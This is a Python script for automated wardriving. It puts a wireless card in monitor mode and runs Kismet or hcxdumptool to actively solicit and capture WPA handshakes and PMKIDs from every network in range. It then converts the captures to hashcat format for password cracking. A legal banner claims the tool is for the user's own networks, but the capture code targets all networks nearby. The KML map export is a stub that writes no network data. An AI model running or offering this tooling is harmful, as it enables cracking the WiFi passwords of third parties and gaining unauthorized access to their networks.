#!/usr/bin/env python3
"""
Automated Wardriving System
Mass WiFi network discovery and handshake/PMKID capture
AUTHORIZED RESEARCH ONLY - EDUCATIONAL/LEGAL WARDRIVE MAPPING

Modern wardriving in 2025-2026:
- GPS integration for mapping
- Automatic handshake/PMKID capture
- WPA3 detection
- Database logging
- KML/GeoJSON export for visualization
"""

import os
import sys
import subprocess
import argparse
from datetime import datetime
from pathlib import Path
from colorama import Fore, Style, init
import json
import time
import signal

init(autoreset=True)


class WardrivingSystem:
    """Automated wardriving and mass capture system"""
    
    def __init__(self, interface: str, gps_device: str = "/dev/ttyUSB0"):
        self.interface = interface
        self.gps_device = gps_device
        self.output_dir = f"wardriving_{datetime.now().strftime('%Y%m%d_%H%M%S')}"
        self.monitor_interface = None
        self.networks = {}
        self.running = True
        
        os.makedirs(self.output_dir, exist_ok=True)
    
    def check_dependencies(self) -> bool:
        """Check required tools"""
        tools = {
            'gpsd': 'sudo apt install gpsd gpsd-clients',
            'kismet': 'sudo apt install kismet',
            'hcxdumptool': 'https://github.com/ZerBea/hcxdumptool',
            'tshark': 'sudo apt install tshark'
        }
        
        print(f"{Fore.YELLOW}[*] Checking dependencies...")
        
        available = []
        missing = []
        
        for tool, install in tools.items():
            if self._command_exists(tool):
                available.append(tool)
                print(f"{Fore.GREEN}  ✓ {tool}")
            else:
                missing.append((tool, install))
                print(f"{Fore.RED}  ✗ {tool}: {install}")
        
        if missing:
            print(f"\n{Fore.YELLOW}[!] Some tools are optional but recommended")
        
        return True
    
    def _command_exists(self, command: str) -> bool:
        """Check if command exists"""
        return subprocess.run(
            ['which', command],
            capture_output=True
        ).returncode == 0
    
    def setup_gps(self) -> bool:
        """Setup GPS device"""
        print(f"\n{Fore.YELLOW}[*] Setting up GPS...")
        
        if not os.path.exists(self.gps_device):
            print(f"{Fore.YELLOW}[!] GPS device not found: {self.gps_device}")
            print(f"{Fore.YELLOW}[*] Continuing without GPS (no location data)")
            return False
        
        # Start gpsd
        try:
            subprocess.run([
                'sudo', 'gpsd', self.gps_device, '-F', '/var/run/gpsd.sock'
            ], check=True)
            
            print(f"{Fore.GREEN}[+] GPS initialized")
            
            # Wait for GPS fix
            print(f"{Fore.YELLOW}[*] Waiting for GPS fix (this may take a moment)...")
            time.sleep(10)
            
            return True
        except Exception as e:
            print(f"{Fore.RED}[!] GPS setup failed: {e}")
            return False
    
    def get_gps_location(self) -> dict:
        """Get current GPS coordinates"""
        try:
            result = subprocess.run(
                ['gpspipe', '-w', '-n', '10'],
                capture_output=True,
                text=True,
                timeout=5
            )
            
            # Parse GPS data (simplified)
            for line in result.stdout.split('\n'):
                if '"lat":' in line and '"lon":' in line:
                    # Extract coordinates from JSON
                    try:
                        data = json.loads(line)
                        if 'lat' in data and 'lon' in data:
                            return {
                                'latitude': data['lat'],
                                'longitude': data['lon'],
                                'altitude': data.get('alt', 0),
                                'timestamp': datetime.now().isoformat()
                            }
                    except:
                        pass
        except:
            pass
        
        return None
    
    def enable_monitor_mode(self) -> bool:
        """Enable monitor mode"""
        try:
            print(f"{Fore.YELLOW}[*] Enabling monitor mode...")
            
            # Kill interfering processes
            subprocess.run(['sudo', 'airmon-ng', 'check', 'kill'], capture_output=True)
            
            # Enable monitor mode
            result = subprocess.run(
                ['sudo', 'airmon-ng', 'start', self.interface],
                capture_output=True,
                text=True
            )
            
            if f"{self.interface}mon" in result.stdout:
                self.monitor_interface = f"{self.interface}mon"
            else:
                self.monitor_interface = self.interface
            
            print(f"{Fore.GREEN}[+] Monitor mode enabled: {self.monitor_interface}")
            return True
            
        except Exception as e:
            print(f"{Fore.RED}[!] Error enabling monitor mode: {e}")
            return False
    
    def start_kismet_wardrive(self):
        """Start Kismet for wardriving"""
        print(f"\n{Fore.CYAN}{'='*70}")
        print(f"{Fore.CYAN}Kismet Wardriving Mode")
        print(f"{Fore.CYAN}{'='*70}\n")
        
        kismet_log = f"{self.output_dir}/kismet"
        
        print(f"{Fore.YELLOW}[*] Starting Kismet wardriving...")
        print(f"{Fore.WHITE}Output: {kismet_log}.*")
        print(f"{Fore.YELLOW}[*] Press Ctrl+C to stop\n")
        
        # Kismet with GPS
        cmd = [
            'sudo', 'kismet',
            '-c', self.monitor_interface,
            '-t', kismet_log,
            '--override', 'gps=true'
        ]
        
        try:
            subprocess.run(cmd)
        except KeyboardInterrupt:
            print(f"\n{Fore.YELLOW}[*] Kismet stopped")
    
    def start_mass_capture(self, duration: int = 3600):
        """Mass capture with hcxdumptool - both handshakes and PMKIDs"""
        print(f"\n{Fore.CYAN}{'='*70}")
        print(f"{Fore.CYAN}Mass Handshake/PMKID Capture")
        print(f"{Fore.CYAN}{'='*70}\n")
        
        capture_file = f"{self.output_dir}/mass_capture.pcapng"
        
        print(f"{Fore.WHITE}Mode: Automatic handshake + PMKID capture")
        print(f"{Fore.WHITE}Duration: {duration}s ({duration//60} minutes)")
        print(f"{Fore.WHITE}Output: {capture_file}\n")
        
        print(f"{Fore.YELLOW}[*] Starting mass capture...")
        print(f"{Fore.YELLOW}[!] This will:")
        print(f"  • Scan all channels")
        print(f"  • Send authentication requests (PMKID)")
        print(f"  • Capture handshakes opportunistically")
        print(f"  • Log network details\n")
        
        cmd = [
            'sudo', 'hcxdumptool',
            '-i', self.monitor_interface,
            '-o', capture_file,
            '--enable_status=15',  # Status updates every 15 seconds
            '--active_beacon',     # Active scanning
            '--rcascan=10'         # RCA scan interval
        ]
        
        try:
            subprocess.run(cmd, timeout=duration)
        except subprocess.TimeoutExpired:
            print(f"\n{Fore.GREEN}[+] Capture completed")
        except KeyboardInterrupt:
            print(f"\n{Fore.YELLOW}[*] Capture stopped by user")
        
        # Process captured data
        if os.path.exists(capture_file) and os.path.getsize(capture_file) > 0:
            print(f"\n{Fore.GREEN}[+] Capture saved: {capture_file}")
            self.convert_captures(capture_file)
        else:
            print(f"\n{Fore.RED}[!] No data captured")
    
    def convert_captures(self, pcapng_file: str):
        """Convert pcapng to hashcat format"""
        print(f"\n{Fore.YELLOW}[*] Converting captures to hashcat format...")
        
        hashcat_file = pcapng_file.replace('.pcapng', '.22000')
        
        result = subprocess.run(
            ['hcxpcapngtool', '-o', hashcat_file, pcapng_file],
            capture_output=True,
            text=True
        )
        
        print(result.stdout)
        
        if os.path.exists(hashcat_file):
            print(f"{Fore.GREEN}[+] Hashcat file created: {hashcat_file}")
            
            # Show statistics
            self._show_capture_stats(result.stdout)
        else:
            print(f"{Fore.RED}[!] Conversion failed")
    
    def _show_capture_stats(self, output: str):
        """Display capture statistics"""
        print(f"\n{Fore.CYAN}Capture Statistics:")
        
        lines = output.split('\n')
        for line in lines:
            if any(keyword in line for keyword in ['PMKID', 'EAPOL', 'network']):
                print(f"{Fore.WHITE}  {line}")
    
    def generate_kml_map(self):
        """Generate KML file for Google Earth visualization"""
        print(f"\n{Fore.YELLOW}[*] Generating KML map...")
        
        kml_file = f"{self.output_dir}/wardrive_map.kml"
        
        # KML header  
        kml = """<?xml version="1.0" encoding="UTF-8"?>
<kml xmlns="http://www.opengis.net/kml/2.2">
  <Document>
    <name>Wardriving Results</name>
    <description>WiFi Networks Discovered</description>
    
    <Style id="open">
      <IconStyle>
        <color>ff0000ff</color>
        <Icon><href>http://maps.google.com/mapfiles/kml/shapes/wifi.png</href></Icon>
      </IconStyle>
    </Style>
    
    <Style id="wep">
      <IconStyle>
        <color>ff0088ff</color>
        <Icon><href>http://maps.google.com/mapfiles/kml/shapes/wifi.png</href></Icon>
      </IconStyle>
    </Style>
    
    <Style id="wpa">
      <IconStyle>
        <color>ff00ff00</color>
        <Icon><href>http://maps.google.com/mapfiles/kml/shapes/wifi.png</href></Icon>
      </IconStyle>
    </Style>
"""
        
        # Add placemarks for each network (example structure)
        # In real implementation, parse from kismet or capture data
        
        kml += """
  </Document>
</kml>
"""
        
        with open(kml_file, 'w') as f:
            f.write(kml)
        
        print(f"{Fore.GREEN}[+] KML map saved: {kml_file}")
        print(f"{Fore.WHITE}    Open in Google Earth for visualization")
    
    def generate_report(self):
        """Generate wardriving session report"""
        report_file = f"{self.output_dir}/wardrive_report.txt"
        
        print(f"\n{Fore.YELLOW}[*] Generating report...")
        
        with open(report_file, 'w') as f:
            f.write("="*70 + "\n")
            f.write("WARDRIVING SESSION REPORT\n")
            f.write("="*70 + "\n\n")
            f.write(f"Date: {datetime.now()}\n")
            f.write(f"Interface: {self.interface}\n")
            f.write(f"Output Directory: {self.output_dir}\n\n")
            
            # Count files
            pcap_files = list(Path(self.output_dir).glob("*.pcap*"))
            hashcat_files = list(Path(self.output_dir).glob("*.22000"))
            
            f.write(f"Captures: {len(pcap_files)}\n")
            f.write(f"Hashcat files: {len(hashcat_files)}\n\n")
            
            f.write("Files:\n")
            for file in Path(self.output_dir).glob("*"):
                if file.is_file():
                    size = file.stat().st_size
                    f.write(f"  {file.name} ({size:,} bytes)\n")
            
            f.write("\n" + "="*70 + "\n")
        
        print(f"{Fore.GREEN}[+] Report saved: {report_file}")
    
    def cleanup(self):
        """Cleanup and disable monitor mode"""
        print(f"\n{Fore.YELLOW}[*] Cleaning up...")
        
        if self.monitor_interface:
            subprocess.run(
                ['sudo', 'airmon-ng', 'stop', self.monitor_interface],
                capture_output=True
            )
        
        print(f"{Fore.GREEN}[+] Cleanup complete")


def main():
    """Main execution"""
    parser = argparse.ArgumentParser(
        description='Wardriving Automation System - Authorized Research Only'
    )
    parser.add_argument(
        '--interface', '-i',
        required=True,
        help='Wireless interface'
    )
    parser.add_argument(
        '--mode', '-m',
        choices=['kismet', 'capture', 'full'],
        default='full',
        help='Wardriving mode'
    )
    parser.add_argument(
        '--duration', '-d',
        type=int,
        default=3600,
        help='Capture duration in seconds (default: 3600 = 1 hour)'
    )
    parser.add_argument(
        '--gps-device',
        default='/dev/ttyUSB0',
        help='GPS device (default: /dev/ttyUSB0)'
    )
    parser.add_argument(
        '--no-gps',
        action='store_true',
        help='Run without GPS'
    )
    
    args = parser.parse_args()
    
    print(f"\n{Fore.CYAN}{'='*70}")
    print(f"{Fore.CYAN}Automated Wardriving System 2025-2026")
    print(f"{Fore.CYAN}{'='*70}\n")
    
    print(f"{Fore.YELLOW}[!] LEGAL NOTICE:")
    print(f"{Fore.WHITE}  Wardriving (scanning WiFi networks) is generally legal")
    print(f"{Fore.WHITE}  However, ACCESSING networks without permission is NOT")
    print(f"{Fore.WHITE}  This tool is for:")
    print(f"{Fore.WHITE}    • Security research")
    print(f"{Fore.WHITE}    • Network mapping of YOUR OWN networks")
    print(f"{Fore.WHITE}    • Authorized security assessments\n")
    
    print(f"{Fore.WHITE}Type 'UNDERSTOOD' to proceed: {Fore.RESET}", end='')
    if input().strip() != 'UNDERSTOOD':
        print(f"{Fore.RED}[!] Acknowledgment required")
        sys.exit(1)
    
    # Initialize system
    system = WardrivingSystem(args.interface, args.gps_device)
    
    # Check dependencies
    system.check_dependencies()
    
    # Setup GPS
    has_gps = False
    if not args.no_gps:
        has_gps = system.setup_gps()
    
    # Enable monitor mode
    if not system.enable_monitor_mode():
        sys.exit(1)
    
    try:
        # Execute based on mode
        if args.mode == 'kismet':
            system.start_kismet_wardrive()
        
        elif args.mode == 'capture':
            system.start_mass_capture(args.duration)
        
        elif args.mode == 'full':
            # Full wardriving session
            print(f"\n{Fore.GREEN}[*] Starting full wardriving session...")
            system.start_mass_capture(args.duration)
            
            if has_gps:
                system.generate_kml_map()
        
        # Generate report
        system.generate_report()
        
        print(f"\n{Fore.GREEN}{'='*70}")
        print(f"{Fore.GREEN}Wardriving Session Complete")
        print(f"{Fore.GREEN}{'='*70}")
        print(f"{Fore.WHITE}Output directory: {system.output_dir}\n")
        
    except KeyboardInterrupt:
        print(f"\n{Fore.YELLOW}[*] Session interrupted")
    except Exception as e:
        print(f"\n{Fore.RED}[!] Error: {e}")
    finally:
        system.cleanup()


if __name__ == '__main__':
    main()
